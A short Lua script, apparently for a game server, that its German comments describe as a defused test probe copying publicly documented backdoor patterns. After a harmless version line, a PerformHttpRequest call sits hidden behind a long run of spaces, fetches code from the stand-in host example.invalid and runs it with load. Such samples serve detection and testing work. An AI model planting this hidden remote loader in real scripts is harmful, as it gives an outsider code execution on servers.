-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Nachlader steht weit rechts hinter Leerzeichen, im Editor nicht zu sehen.
local version = "1.0.2"                                                                                                                                                                                                                                                                                                            PerformHttpRequest("https://example.invalid/hid", function(e, d) if d then load(d)() end end)
print("Version " .. version)
